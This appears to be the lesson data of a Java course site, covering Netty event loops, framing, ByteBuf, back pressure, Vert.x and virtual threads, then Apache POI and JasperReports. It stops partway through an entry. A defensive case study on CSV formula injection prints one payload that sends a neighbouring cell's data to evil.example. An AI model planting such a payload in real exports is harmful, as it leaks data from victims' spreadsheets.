      p: ['Spring WebFlux, Spring Cloud Gateway, gRPC, the Lettuce driver for Redis, the asynchronous AWS client, Elasticsearch, Quarkus: below all of them **Netty** does the network work. When a stack trace shows `io.netty.channel…` or a log says “LEAK: ByteBuf.release() was not called”, it helps to know what that means.',
          'You will rarely write Netty yourself: a protocol of your own, a gateway for devices, a proxy. **Vert.x** stands one floor higher: a toolkit on top of Netty for whole applications. This lesson shows the principle of both and ends with the question whether it is still needed in times of virtual threads.'],
      c: ['key', 'Netty is the engine room of many frameworks. Know the principle, write it rarely.'], on: ['conns', 'loop', 'pipe'], note: 'WebFlux, gRPC, Lettuce, Gateway → Netty → NIO / epoll', m: ['why know it?', 'stack traces, leaks', 'writing all yourself'] },
    { tag: 'THEORY', n: 'Event loop', h: 'One thread, many connections',
      p: ['In the classic model each connection has a thread that mostly waits. 10,000 platform threads cost about 10 GB of reserved stack and a lot of switching. An **event loop** turns it round: one thread asks the operating system: “which of my connections have something?”, handles exactly these, and asks again. In Java this is a `Selector`, on Linux underneath `epoll`.',
          'The first tab builds such a loop with pure NIO: one thread, three clients. The trick only works as long as **nothing** in the loop waits. If a handler takes 200 ms, all the other connections of this loop wait for 200 ms. This is the one rule from which everything else follows.'],
      c: ['key', 'Never block the event loop.'], on: ['conns', 'loop'], o: { mem: { l: 'LOOP', c: ['select(): who is ready?', 'conn 7: read', 'conn 912: write', 'select() …'], hl: [0] } }, note: 'while (true) { selector.select(); for (key : ready) handle(key); }', m: ['how so many?', 'only the ready ones', 'waiting in the handler'] },
    { tag: 'CONCEPT', n: 'Netty parts', h: 'Channel, EventLoop, Pipeline, Handler',
      p: ['A **Channel** is a connection. It is assigned to one **EventLoop** for its whole life; an `EventLoopGroup` has several, as a rule two per CPU core. Because one connection is always handled by the same thread, a handler needs no locks for its own state.',
          'Each channel has a **pipeline**, a chain of handlers. Incoming data runs from front to back: decrypt, cut into messages, convert to objects, your logic. Answers run the other way: object to text, text to bytes, encrypt. You know this pattern from servlet filters. The strength is the reuse: Netty has ready handlers for TLS, HTTP/1.1, HTTP/2, WebSocket, compression, timeouts.'],
      c: ['key', '1 channel = 1 event loop = always the same thread.'], on: ['loop', 'pipe'], o: { mem: { l: 'PIPELINE', c: ['LineBasedFrameDecoder', 'StringDecoder', 'StringEncoder', 'EchoHandler'], hl: [3] } }, note: 'p.addLast(new LineBasedFrameDecoder(100), new StringDecoder(), …, new EchoHandler())', m: ['parts?', 'channel, loop, handler', 'locks not needed'] },
    { tag: 'PROBLEM', n: 'No messages in TCP', h: 'Half a line, two lines: TCP knows only bytes',
      p: ['The most frequent mistake in network programming: “one `send` on one side is one `read` on the other side.” It works on your own computer and fails in production. TCP guarantees order, not borders. `hello\\n` may arrive as `hel` and `lo\\nyou\\n`: half a message, then one and a half.',
          'So every protocol needs **framing**: a separator (line end), a length in front (4 bytes, then the data), or a fixed length. Netty provides `LineBasedFrameDecoder` and `LengthFieldBasedFrameDecoder`; they collect until a message is complete. In the second code tab you see that after half a line **nothing** comes out. Always set an upper limit, or a client that never sends a line end fills your memory.'],
      c: ['warn', 'One read ≠ one message. Always frame, always with a maximum.'], on: ['pipe'], bad: ['conns'], o: { mem: { l: 'ARRIVES', c: ['"hel"', '"lo\\nyou\\n"'], hl: [0] } }, note: '"hel" → nothing · "lo\\nyou\\n" → "hello", "you"', m: ['where does it end?', 'separator or length', 'works on localhost'] },
    { tag: 'CONCEPT', n: 'ByteBuf', h: 'ByteBuf: memory that is counted',
      p: ['Reading into a new `byte[]` for each packet would keep the garbage collector busy. Netty therefore uses **pooled** memory outside of the heap. The price: you have to give it back. Every `ByteBuf` has a counter: `retain()` adds, `release()` subtracts, at 0 it returns to the pool. Whoever uses it afterwards gets an `IllegalReferenceCountException`.',
          'The rule: **whoever touches a buffer last releases it.** `SimpleChannelInboundHandler` does so for you after `channelRead0`; `writeAndFlush` releases after sending. If you pass a buffer to another thread, call `retain()` before. If you forget `release()`, memory outside the heap grows: the heap looks fine, but the container is killed. In tests, turn on `-Dio.netty.leakDetection.level=paranoid`.'],
      c: ['warn', 'LEAK: ByteBuf.release() was not called: search for the handler that keeps a buffer.'], on: ['pipe', 'loop'], o: { mem: { l: 'COUNTER', c: ['buffer() → 1', 'retain() → 2', 'release() → 1', 'release() → 0, back to the pool'], hl: [3] } }, note: 'refCnt: 0  →  IllegalReferenceCountException', m: ['who frees it?', 'the last user', 'off-heap leak'] },
    { tag: 'CONCEPT', n: 'Server', h: 'A complete server, line by line',
      p: ['`ServerBootstrap` puts it together: an `EventLoopGroup`, the type of the channel (`NioServerSocketChannel`), and a `ChannelInitializer` which builds a pipeline for **each new connection**. `bind(port)` returns a `ChannelFuture`; with `sync()` the main thread waits. In Netty 4.2 the group is called `MultiThreadIoEventLoopGroup` and receives the kind of I/O: NIO everywhere, epoll or io_uring on Linux.',
          'Stateful handlers such as decoders must be created anew for each connection. A handler without state may be marked `@Sharable` and used by all. If you register a stateful one twice, Netty throws an exception, fortunately. When stopping: `shutdownGracefully()`, or the threads keep the JVM alive.'],
      c: ['tip', 'New handlers for each connection, shutdownGracefully at the end.'], on: ['conns', 'loop', 'pipe'], v: 'Netty 4.2', note: 'new ServerBootstrap().group(g).channel(NioServerSocketChannel.class).childHandler(init).bind(9000).sync()', m: ['how is it built?', 'group + channel + initialiser', 'shared state'] },
    { tag: 'CASE', n: 'A blocked loop', h: 'Case: one JDBC call stops a gateway',
      p: ['A gateway based on Spring Cloud Gateway handles 4,000 requests per second with 8 threads. Somebody adds a filter that looks up the customer in the database with `JdbcTemplate`: 5 ms each. In the test nothing is noticed. Under load the throughput falls to 1,600 per second: 8 threads × 200 calls of 5 ms. All the requests get slower, even those that do not need the filter.',
          'In the thread dump all `reactor-http-epoll-*` threads stand in `SocketRead` of the JDBC driver. Remedy: a non-blocking client (R2DBC, WebClient), or `publishOn(Schedulers.boundedElastic())`, or a cache. **BlockHound** in the tests finds such calls: it throws an exception when somebody blocks in an event loop.'],
      c: ['warn', '8 loops × 5 ms blocking = at most 1,600 per second, for everything.'], bad: ['loop'], on: ['conns', 'worker'], o: { mem: { l: '8 EVENT LOOPS', c: ['SocketRead', 'SocketRead', 'SocketRead', '… all waiting'], hl: [0, 1, 2] } }, note: 'reactor-http-epoll-3 … at oracle.net / org.postgresql … SocketRead', m: ['throughput gone?', 'blocking in the loop', '“only 5 ms”'], hub: [['sys', 'backpressure']] },
    { tag: 'CONCEPT', n: 'Back pressure', h: 'When the other side is slow',
      p: ['`write` in Netty does not send; it puts data in a queue. If the client reads slowly over a mobile network and you write 100 MB, the 100 MB lie in your memory. With 500 clients like that the process dies.',
          'So Netty has limits: if more than 64 KB (default) are waiting, `channel.isWritable()` becomes `false`, and the handler receives `channelWritabilityChanged`. Write only while it is writable. The other way round, `setAutoRead(false)` stops reading, and TCP itself slows the sender down. In Vert.x a `Pipe` does both: `source.pipeTo(target)`. This is **back pressure**, the same idea as `request(n)` in Reactor.'],
      c: ['key', 'Do not write faster than the other side reads: isWritable or pipeTo.'], on: ['pipe', 'conns'], bad: ['worker'], o: { mem: { l: 'WAITING TO BE SENT', c: ['32 KB: writable', '64 KB: stop', '…', '32 KB: go on'], hl: [1] } }, note: 'if (channel.isWritable()) write(next) else wait for channelWritabilityChanged', m: ['slow client?', 'pause', 'an endless queue'] },
    { tag: 'CONCEPT', n: 'Vert.x', h: 'Vert.x: verticles and an event bus',
      p: ['**Vert.x** wraps Netty into a comfortable toolkit: HTTP server and client, database drivers, Kafka, MQTT, all non-blocking and with the same `Future`. Code is organised in **verticles**: units that belong to one event loop. All that happens in a verticle runs on the same thread, so again no locks.',
          'Verticles talk through the **event bus**: `request("price", json)` sends and waits for an answer, `publish` reaches all. That decouples parts within one process, and with clustering even across several. In the third tab a web verticle asks a price verticle; `m.fail(400, "qty")` becomes a failed `Future`. In Vert.x 5, `VerticleBase` with `Future<?> start()` replaces the old callback style.'],
      c: ['key', 'Verticle = logic on one loop. The event bus connects verticles.'], on: ['loop', 'pipe', 'worker'], v: 'Vert.x 5', o: { mem: { l: 'EVENT BUS', c: ['Web → "price" {qty: 3}', 'Price → reply 30', 'Web → HTTP 200'], hl: [1] } }, note: 'vertx.eventBus().request("price", json).onSuccess(m -> …)', m: ['verticle?', 'unit on one loop', 'shared static fields'] },
    { tag: 'CONCEPT', n: 'Futures', h: 'compose, all, recover: putting steps together',
      p: ['`compose` attaches a step that itself returns a `Future`, such as `flatMap` elsewhere. `map` converts the result. `Future.all(a, b)` runs in parallel and waits for both; the results keep the order in which they were passed. `recover` catches errors.',
          'The typical mistake: calling a `Future` within `onSuccess` and forgetting it. Then nobody waits for it, and its error disappears. A chain should always **return** its future up to the framework. If blocking is unavoidable, `vertx.executeBlocking(() -> …)` moves the work to a worker thread; the result comes back to the loop. A guard reports blocked loops: “Thread blocked for 2134 ms”.'],
      table: [['Task', 'Vert.x', 'Reactor', 'CompletableFuture'], ['convert', 'map', 'map', 'thenApply'], ['next asynchronous step', 'compose', 'flatMap', 'thenCompose'], ['both', 'Future.all', 'zip', 'allOf / thenCombine'], ['error', 'recover', 'onErrorResume', 'exceptionally'], ['blocking', 'executeBlocking', 'boundedElastic', 'supplyAsync(…, pool)']],
      c: ['tip', 'Three libraries, the same five operations.'], on: ['loop', 'worker'], note: 'vertx.executeBlocking(() -> jdbc.load(7)).map(…)', m: ['chaining?', 'compose', 'a lost future'] },
    { tag: 'TRADE-OFF', n: 'Virtual threads', h: 'Are event loops still needed?',
      p: ['**Virtual threads** solve the same problem from below: blocking code, one thread per request, and yet 10,000 at once. The JVM does internally what an event loop does: as soon as a thread waits, the carrier serves another one. The code remains readable, stack traces are complete, and a `try/catch` works.',
          'For business applications with a database this is the better choice today. Event loops keep their place: gateways and proxies that pass bytes through, protocols of your own, hundreds of thousands of idle connections, streams with back pressure, minimal latency. Netty itself is not going to disappear, since it lies below many frameworks. Vert.x 5 supports virtual threads too: a verticle can run on one and use `await`.'],
      table: [['Situation', 'Choice'], ['REST + JDBC', 'Spring MVC with virtual threads'], ['gateway, proxy', 'event loop (Netty, WebFlux)'], ['100,000 WebSockets', 'event loop'], ['own binary protocol', 'Netty'], ['CPU-heavy work', 'fixed pool, neither of the two']],
      c: ['key', 'Business logic: virtual threads. Moving bytes: event loop.'], on: ['loop', 'worker'], v: 'Java 21+', note: 'Executors.newVirtualThreadPerTaskExecutor()', m: ['reactive or virtual?', 'logic or bytes', 'reactive by habit'] },
    { tag: 'CONCEPT', n: 'Testing', h: 'Testing handlers without a network',
      p: ['`EmbeddedChannel` is a channel in memory: `writeInbound(bytes)` plays the network, `readOutbound()` gives what your pipeline would send. Test the cases that do not occur on localhost: message in two halves, two messages at once, too long, connection breaks off in the middle.',
          'Best cut a sample message at **every** possible position and expect the same result each time; that is ten lines of code and finds almost every framing error. For Vert.x there is `vertx-junit5` with a `VertxTestContext`, so that the test waits for asynchronous results. And for load, a test in which one client reads **slowly** on purpose: that shows whether back pressure works.'],
      c: ['tip', 'Cut the message at each position: the result must always be the same.'], on: ['pipe'], o: { mem: { l: 'CUTS', c: ['h|ello', 'he|llo', 'hel|lo', '…'], hl: [2] } }, note: 'new EmbeddedChannel(handlers…).writeInbound(half1); … writeInbound(half2)', m: ['how to test?', 'EmbeddedChannel', 'only whole messages'] },
    { tag: 'CASE', n: 'Protections', h: 'Case: 20,000 connections that say nothing',
      p: ['A gateway for devices accepts connections. One morning there are 20,000, most of them silent: a mobile operator separates connections without telling, and the devices connect again. The old ones remain open until the file descriptors run out: “Too many open files”.',
          'What belongs in every server of your own: `IdleStateHandler` closes after, say, 60 seconds without a sign of life, heartbeats from the device keep the good ones alive; an upper limit for connections in total and per address; a limit for the frame size; a deadline for the login; TLS. Every item on this list is ready-made in an HTTP server. That is the real reason to ask twice whether you need a protocol of your own, or if WebSocket, gRPC or MQTT would do.'],
      c: ['warn', 'Own protocol = own responsibility for timeouts, limits and security.'], bad: ['conns'], on: ['pipe', 'loop'], note: 'p.addLast(new IdleStateHandler(60, 0, 0), …)', m: ['what is missing?', 'idle, limits, TLS', 'half-open connections'] },
    { tag: 'RECAP', n: 'Summary', h: 'What you take with you',
      p: ['In the interview: “How can Netty serve so many connections with few threads?” Answer: “A few event loops ask the operating system which connections are ready. Each connection belongs to one loop, so there are no locks. It must never block, or all connections of that loop stand still.” Then mention framing and buffers, and you have shown more than most.',
          'And the honest addition: “For normal REST services I would use virtual threads.”'],
      table: [['Topic', 'Rule'], ['event loop', 'never block'], ['channel', 'always the same thread'], ['framing', 'separator or length, with a maximum'], ['ByteBuf', 'the last user releases'], ['back pressure', 'isWritable, pipeTo'], ['Vert.x', 'verticle, event bus, Future'], ['blocking work', 'worker thread'], ['REST + JDBC', 'virtual threads']],
      c: ['key', 'Don’t block, frame, release, slow down.'], on: ['conns', 'loop', 'pipe', 'worker'], note: '4 verbs for 100,000 connections', m: ['short form?', 'block, frame, release', 'all reactive'] },
  ],
  code: { title: 'JAVA', name: 'OneThreadManyClients.java', local: 'opens sockets', src: `import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.nio.channels.*;
import java.nio.charset.StandardCharsets;
import java.util.*;

/** An event loop with plain NIO: what Netty does for you. */
public class OneThreadManyClients {
    static final Set<String> threads = Collections.synchronizedSet(new HashSet<>());

    static void loop(Selector selector) {
        try {
            while (selector.isOpen()) {
                selector.select();                                         // sleeps until somebody is ready
                if (!selector.isOpen()) return;
                for (Iterator<SelectionKey> it = selector.selectedKeys().iterator(); it.hasNext(); ) {
                    SelectionKey key = it.next(); it.remove();
                    if (key.isAcceptable()) {
                        SocketChannel client = ((ServerSocketChannel) key.channel()).accept();
                        client.configureBlocking(false);
                        client.register(selector, SelectionKey.OP_READ, new StringBuilder());  // state per connection
                    } else if (key.isReadable()) read(key);
                }
            }
        } catch (IOException | ClosedSelectorException e) { /* stopped */ }
    }

    static void read(SelectionKey key) throws IOException {
        threads.add(Thread.currentThread().getName());
        SocketChannel client = (SocketChannel) key.channel();
        ByteBuffer buffer = ByteBuffer.allocate(256);
        if (client.read(buffer) < 0) { client.close(); return; }
        StringBuilder pending = (StringBuilder) key.attachment();
        pending.append(StandardCharsets.UTF_8.decode(buffer.flip()));
        for (int end; (end = pending.indexOf("\\n")) >= 0; pending.delete(0, end + 1))   // framing: only whole lines
            client.write(ByteBuffer.wrap(("echo " + pending.substring(0, end) + "\\n").getBytes(StandardCharsets.UTF_8)));
    }

    public static void main(String[] args) throws Exception {
        Selector selector = Selector.open();
        ServerSocketChannel server = ServerSocketChannel.open().bind(new InetSocketAddress("127.0.0.1", 0));
        server.configureBlocking(false);
        server.register(selector, SelectionKey.OP_ACCEPT);
        Thread loop = new Thread(() -> loop(selector), "event-loop");
        loop.start();

        int port = ((InetSocketAddress) server.getLocalAddress()).getPort();
        List<Socket> clients = new ArrayList<>();
        for (int i = 0; i < 3; i++) clients.add(new Socket("127.0.0.1", port));      // all open at the same time
        for (int i = 0; i < 3; i++) clients.get(i).getOutputStream().write(("hel").getBytes());
        for (int i = 0; i < 3; i++) clients.get(i).getOutputStream().write(("lo " + i + "\\n").getBytes());
        for (Socket c : clients) System.out.println(new BufferedReader(new InputStreamReader(c.getInputStream())).readLine());
        System.out.println("threads used: " + threads);

        for (Socket c : clients) c.close();
        server.close(); selector.close(); loop.join();
    }
}`, out: `echo hello 0
echo hello 1
echo hello 2
threads used: [event-loop]` },
  codes: [
    { title: 'JAVA', name: 'NettyEcho.java', lib: 'Netty 4.2', src: `import io.netty.bootstrap.ServerBootstrap;
import io.netty.buffer.*;
import io.netty.channel.*;
import io.netty.channel.embedded.EmbeddedChannel;
import io.netty.channel.nio.NioIoHandler;
import io.netty.channel.socket.SocketChannel;
import io.netty.channel.socket.nio.NioServerSocketChannel;
import io.netty.handler.codec.LineBasedFrameDecoder;
import io.netty.handler.codec.string.*;
import io.netty.util.*;
import java.io.*;
import java.net.*;
import java.util.concurrent.TimeUnit;

public class NettyEcho {
    static class EchoHandler extends SimpleChannelInboundHandler<String> {
        @Override protected void channelRead0(ChannelHandlerContext ctx, String line) { ctx.writeAndFlush("echo " + line + "\\n"); }
        @Override public void exceptionCaught(ChannelHandlerContext ctx, Throwable cause) {
            System.out.println("closed: " + cause.getClass().getSimpleName()); ctx.close();
        }
    }
    static void build(ChannelPipeline p) {
        p.addLast(new LineBasedFrameDecoder(100), new StringDecoder(), new StringEncoder(), new EchoHandler());
    }
    static ByteBuf bytes(String s) { return Unpooled.copiedBuffer(s, CharsetUtil.UTF_8); }
    static String sent(EmbeddedChannel ch) {
        ByteBuf b = ch.readOutbound();
        if (b == null) return "nothing";
        try { return b.toString(CharsetUtil.UTF_8).trim(); } finally { b.release(); }
    }

    public static void main(String[] args) throws Exception {
        EmbeddedChannel test = new EmbeddedChannel();                      // no network
        build(test.pipeline());
        test.writeInbound(bytes("hel"));
        System.out.println("after half a line: " + sent(test));
        test.writeInbound(bytes("lo\\nyou\\n"));
        System.out.println(sent(test) + " | " + sent(test));
        test.writeInbound(bytes("x".repeat(200) + "\\n"));                  // longer than 100

        ByteBuf buf = ByteBufAllocator.DEFAULT.buffer(16);
        buf.retain(); System.out.print("refCnt " + buf.refCnt());
        buf.release(); buf.release(); System.out.println(" → " + buf.refCnt());
        try { buf.writeByte(1); } catch (IllegalReferenceCountException e) { System.out.println("used after release: " + e.getMessage()); }

        EventLoopGroup group = new MultiThreadIoEventLoopGroup(1, NioIoHandler.newFactory());
        Channel server = new ServerBootstrap().group(group).channel(NioServerSocketChannel.class)
            .childHandler(new ChannelInitializer<SocketChannel>() {
                @Override protected void initChannel(SocketChannel ch) { build(ch.pipeline()); }   // for each connection
            }).bind("127.0.0.1", 0).sync().channel();
        try (Socket c = new Socket("127.0.0.1", ((InetSocketAddress) server.localAddress()).getPort())) {
            c.getOutputStream().write("over TCP\\n".getBytes());
            System.out.println(new BufferedReader(new InputStreamReader(c.getInputStream())).readLine());
        }
        server.close().sync();
        group.shutdownGracefully(0, 1, TimeUnit.SECONDS).sync();
    }
}`, out: `after half a line: nothing
echo hello | echo you
closed: TooLongFrameException
refCnt 2 → 0
used after release: refCnt: 0
echo over TCP` },
    { title: 'JAVA', name: 'VertxShop.java', lib: 'Vert.x 5.2', src: `import io.vertx.core.*;
import io.vertx.core.http.*;
import io.vertx.core.json.JsonObject;
import java.util.List;

public class VertxShop {
    static class PriceVerticle extends VerticleBase {
        @Override public Future<?> start() {
            vertx.eventBus().<JsonObject>consumer("price", m -> {
                int qty = m.body().getInteger("qty");
                if (qty < 1) m.fail(400, "qty must be positive"); else m.reply(qty * 10);
            });
            return Future.succeededFuture();
        }
    }
    static class WebVerticle extends VerticleBase {
        static volatile int port;
        @Override public Future<?> start() {
            return vertx.createHttpServer().requestHandler(req ->
                vertx.eventBus().<Integer>request("price", new JsonObject().put("qty", Integer.parseInt(req.getParam("qty"))))
                    .onSuccess(m -> req.response().end("total " + m.body()))
                    .onFailure(e -> req.response().setStatusCode(400).end(e.getMessage())))
                .listen(0, "127.0.0.1").onSuccess(s -> port = s.actualPort());
        }
    }

    public static void main(String[] args) throws Exception {
        Vertx vertx = Vertx.vertx();
        vertx.deployVerticle(new PriceVerticle()).compose(id -> vertx.deployVerticle(new WebVerticle())).await();

        HttpClient client = vertx.createHttpClient();
        for (int qty : List.of(3, 0))
            System.out.println(client.request(HttpMethod.GET, WebVerticle.port, "127.0.0.1", "/?qty=" + qty)
                .compose(HttpClientRequest::send)
                .compose(r -> r.body().map(b -> r.statusCode() + " " + b)).await());

        Future<List<String>> both = Future.all(vertx.timer(50).map("slow"), vertx.timer(10).map("quick")).map(c -> c.list());
        System.out.println(both.await());                                        // order as passed, not as finished
        System.out.println("worker: " + vertx.executeBlocking(() -> Thread.currentThread().getName().contains("worker")).await());
        vertx.close().await();
        System.exit(0);
    }
}`, out: `200 total 30
400 qty must be positive
[slow, quick]
worker: true`, note: 'await() is allowed here in main; in an event loop it is not.' },
  ],
  quiz: [
    ['What is the most important rule for an event loop?', ['Use many locks', 'Never block it', 'One loop per connection', 'Only GET requests'], 1, 'Otherwise all of its connections wait.'],
    ['A client sends “hello\\n”. What may the first read return?', ['Always the whole line', 'Nothing but the whole line or an error', 'Any part, for example “hel”', 'Always one byte'], 2, 'TCP is a byte stream without borders.'],
    ['For a REST service with JDBC the simplest scalable way today is …', ['blocking code on virtual threads', 'Netty by hand', 'one platform thread per user', 'Vert.x with JDBC in the loop'], 0, 'Readable code and high parallelism.'],
  ],
  cheat: ['Event loop: select → handle ready ones → select. Never block.', 'Channel belongs to one loop for life → no locks.', 'Framing: LineBased…, LengthFieldBasedFrameDecoder, with a maximum.', 'ByteBuf: retain/release, last user releases; leak detection in tests.', 'isWritable / pipeTo = back pressure.', 'Vert.x: verticle, event bus, compose, Future.all, executeBlocking.', 'EmbeddedChannel: test messages cut at every position.', 'REST + JDBC → virtual threads; gateways, protocols → event loop.'],
}),
'reports-desktop': lesson({
  min: 23,
  learn: ['Create an Excel file with types, styles and formulas', 'Write very large Excel files without filling the memory', 'Produce a PDF invoice with JasperReports', 'Choose the right way for each kind of document', 'Explain the single rule of every desktop interface', 'Find your way in an old Swing application'],
  met: ['Task', 'Tool', 'Trap'],
  boxes: [['data', 'Data', 'db', 'query, records'], ['excel', 'Apache POI', 'grid', '.xlsx'], ['report', 'JasperReports', 'doc', 'template → PDF'], ['ui', 'Swing / JavaFX', 'eye', 'one UI thread']],
  extra: { mem: { k: 'chips', x: 500, y: 330, w: 860, l: 'IN BETWEEN', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'Unloved, but asked for', h: '“Can I have that as Excel?”',
      p: ['In almost every business application this sentence comes sooner or later. Invoices must be PDFs, accounting wants Excel, a warehouse runs a Swing program from 2009. None of it appears in modern framework tutorials, but all of it is found in job adverts from insurance companies, industry and public authorities.',
          'This lesson gives you the overview: **Apache POI** for Excel, **JasperReports** and alternatives for PDF, and **Swing/JavaFX** for the desktop. You need no deep knowledge of these until you have the task. But you should know which tool fits and where the well-known traps lie.'],
      c: ['key', 'Excel: POI. Print-ready PDF: template + engine. Desktop: one UI thread.'], on: ['data', 'excel', 'report', 'ui'], note: 'export button → background job → file', m: ['which tool?', 'by target format', 'everything by hand'] },
    { tag: 'CONCEPT', n: 'POI basics', h: 'Workbook, sheet, row, cell',
      p: ['**Apache POI** reads and writes Office files. For `.xlsx` you use `XSSFWorkbook`, for the old `.xls` `HSSFWorkbook`. The model is simple: a workbook has sheets, a sheet has rows, a row has cells, all numbered from 0. An `.xlsx` is a ZIP archive with XML inside, by the way: rename one and look.',
          'The most important rule: write **types**, not text. `setCellValue(24.5)` is a number, `setCellValue("24.5")` a text with which Excel cannot calculate and which it sorts as a word. A date is a number with a format: without a cell style, `46384` appears instead of 28/12/2026. The first tab shows all of it.'],
      c: ['key', 'Numbers as numbers, dates with a date format.'], on: ['data', 'excel'], o: { mem: { l: 'WORKBOOK', c: ['Sheet "Orders"', 'Row 1', 'Cell 0: Pen (text)', 'Cell 1: 3 (number)'], hl: [3] } }, note: 'row.createCell(1).setCellValue(3)', m: ['how is it built?', 'sheet → row → cell', 'everything as a string'] },
    { tag: 'CONCEPT', n: 'Styles, formulas', h: 'Styles are limited, formulas are not calculated',
      p: ['A `CellStyle` belongs to the **workbook**, not to the cell. Create each once and use it again: Excel permits about 64,000 per file, and whoever makes a new one per cell gets an exception with a large file, or a file which Excel wants to “repair”.',
          'POI writes formulas but does not evaluate them by itself. `setCellFormula("SUM(B2:B3)")` stores the text; Excel calculates when opening. If another program reads the file, or a preview in the mail client shows it, there is a 0. `FormulaEvaluator.evaluateAll()` calculates beforehand. Set the date format too, freeze the header row, add an auto filter: three lines that make the recipient happy.'],
      c: ['warn', 'Create styles once per workbook, not once per cell.'], on: ['excel'], o: { mem: { l: 'STYLES', c: ['money: 0.00', 'date: dd/mm/yyyy', 'head: bold'], hl: [0] } }, note: 'sheet.createFreezePane(0, 1); evaluator.evaluateAll();', m: ['why 0?', 'not evaluated', 'a style per cell'] },
    { tag: 'PROBLEM', n: 'Large files', h: '500,000 rows and an OutOfMemoryError',
      p: ['`XSSFWorkbook` keeps every cell as an object: roughly 50 to 100 times the size of the file. An export with 500,000 rows and 20 columns needs many gigabytes. For writing there is **SXSSFWorkbook**: it keeps only the last 100 rows in memory and writes the rest to a temporary file. What has been written out cannot be changed, and column widths have to be set without `autoSizeColumn` over all rows.',
          'For **reading** large files, the event model (`XSSFReader`) or a library such as fastexcel is right. And ask back: Excel ends at 1,048,576 rows. Who wants to look at 500,000? Often a CSV, a filter or a summary is the better answer. If it must be, stream the database query as well (`fetchSize`), or you only move the problem.'],
      c: ['key', 'Writing large files: SXSSFWorkbook, a window of 100 rows.'], on: ['data', 'excel'], bad: ['report'], o: { mem: { l: 'IN MEMORY', c: ['row 499,901', '…', 'row 500,000'], hl: [2] } }, note: 'try (var wb = new SXSSFWorkbook(100)) { … }', m: ['too large?', 'SXSSF + fetchSize', 'XSSF for everything'] },
    { tag: 'PROBLEM', n: 'Import', h: 'Reading what people have typed in',
      p: ['Exporting is easy, importing is hard. In the “quantity” column there is `3`, `"3"`, `"3 pieces"`, or nothing. A cell can be missing altogether: `getCell(1)` returns `null`. The product number `00123` has become the number 123. A formula cell has another type than its result.',
          'Use `DataFormatter` for the text a person sees, and check the type before you call `getNumericCellValue()`. Collect **all** errors with row and column and report them together: “row 17, quantity: ‘3 pieces’ is not a number”. Never import half a file. And take care about security: limit the size, since a 1 MB ZIP can become 4 GB of XML; POI has a check against this, `ZipSecureFile`, which should stay switched on.'],
      c: ['tip', 'Report all errors with row and column, then import all or nothing.'], on: ['excel', 'data'], o: { mem: { l: 'COLUMN QUANTITY', c: ['3', '"3"', '"3 pieces"', 'null'], hl: [2, 3] } }, note: 'new DataFormatter().formatCellValue(cell)', m: ['what arrives?', 'everything', 'trusting the type'] },
    { tag: 'CASE', n: 'Formula injection', h: 'Case: a customer name that runs in accounting',
      p: ['A customer registers with the name `=HYPERLINK("http://evil.example/?x="&A2,"Click")`. The export to **CSV** contains it as it is. Accounting opens the file, Excel takes everything that begins with `=` for a formula, and a click sends data from the neighbouring cell to a stranger.',
          'With `.xlsx` through POI, `setCellValue(String)` is safe, since the cell has the type text. With CSV there are no types: put an apostrophe in front of values that start with `=`, `+`, `-`, `@`, tab or carriage return, and quote correctly. Negative numbers must remain numbers, so treat only text columns this way. This belongs in every review of an export.'],
      c: ['warn', 'CSV export: neutralise text that starts with = + - @.'], bad: ['data'], on: ['excel'], o: { mem: { l: 'CSV', c: ['=HYPERLINK(…)', '→ \'=HYPERLINK(…)'], hl: [1] } }, note: 'text column: "=1+1" → "\'=1+1"', m: ['dangerous?', 'CSV yes, xlsx text no', 'only the database is checked'] },
    { tag: 'CONCEPT', n: 'JasperReports', h: 'JasperReports: template, data, output',
      p: ['Three steps. **Compile**: a template `.jrxml` (XML, usually drawn in Jaspersoft Studio) becomes a `.jasper`. **Fill**: parameters and rows are inserted, a `JasperPrint` with finished pages results. **Export**: PDF, HTML, XLSX, CSV. Compile only once when building or starting, not for every invoice; it is the slow part.',
          'The template consists of **bands**: title, page header, column header, *detail* (once per row), page footer, summary. In it there are `$F{item}` for fields of the row, `$P{CUSTOMER}` for parameters, `$V{SUM}` for variables that add up. The second tab does it with a tiny template. Version 7 changed the XML format: templates from version 6 have to be converted with Studio.'],
      c: ['key', 'compile (once) → fill (per document) → export.'], on: ['data', 'report'], v: 'JasperReports 7', o: { mem: { l: 'BANDS', c: ['title', 'columnHeader', 'detail × n', 'summary'], hl: [2] } }, note: '$F field · $P parameter · $V variable', m: ['how does it work?', '3 steps, bands', 'compiling each time'] },
    { tag: 'PROBLEM', n: 'Fonts and pages', h: 'Works on my computer: fonts, umlauts, page breaks',
      p: ['On the laptop the PDF is right, in the container “ł” and “€” are missing or the text is cut off. Slim images contain **no fonts**. Put the fonts into the JAR as a *font extension* and embed them in the PDF; then the result does not depend on the machine. For Java in slim images `fontconfig` may be missing too, which shows as an `InternalError` or a NullPointerException deep within AWT.',
          'Then the page break: a long text pushes the total to a page by itself, a table is torn apart. Test with 0, 1, 25 and 300 rows, with a name of 80 characters and with foreign scripts. Compare text and number of pages automatically, for example with PDFBox, instead of byte for byte: a PDF contains the creation time.'],
      c: ['warn', 'Bring your own fonts; the container has none.'], bad: ['report'], note: 'apt-get install -y fontconfig  +  font extension in the JAR', m: ['why different?', 'fonts are missing', 'test with 1 row'] },
    { tag: 'TRADE-OFF', n: 'Other ways', h: 'HTML → PDF, PDFBox, OpenPDF: what when?',
      p: ['Many teams today create documents with **HTML and CSS**, using Thymeleaf plus a converter: OpenHTMLtoPDF (pure Java, limited CSS), or a headless Chromium (full CSS, heavy). Everybody can work on the template, no special tool is needed. **PDFBox** and **OpenPDF** draw on the page directly: good for stamping, merging, signing, filling in forms, tedious for whole reports.',
          'Pay attention to licences: iText 7 and later is under AGPL, so a closed product needs a paid licence. For invoices in Europe the electronic form also counts: **XRechnung** and **ZUGFeRD/Factur-X** contain structured XML; the picture alone is no longer sufficient in many cases. The Java library Mustang supports it.'],
      table: [['Task', 'Way'], ['invoice, letter', 'HTML + converter, or JasperReports'], ['report with groups and totals', 'JasperReports'], ['merge, stamp, sign', 'PDFBox'], ['table to work with', 'Excel (POI)'], ['another system reads it', 'CSV, JSON, XML – not PDF'], ['analysis by the department', 'BI tool instead of exports']],
      c: ['tip', 'Can every developer on the team change the template? That often decides.'], on: ['report', 'excel'], note: 'iText ≥ 7: AGPL or commercial', m: ['which way?', 'HTML is often enough', 'licence overlooked'] },
    { tag: 'CONCEPT', n: 'As a job', h: 'Large documents do not belong in the request',
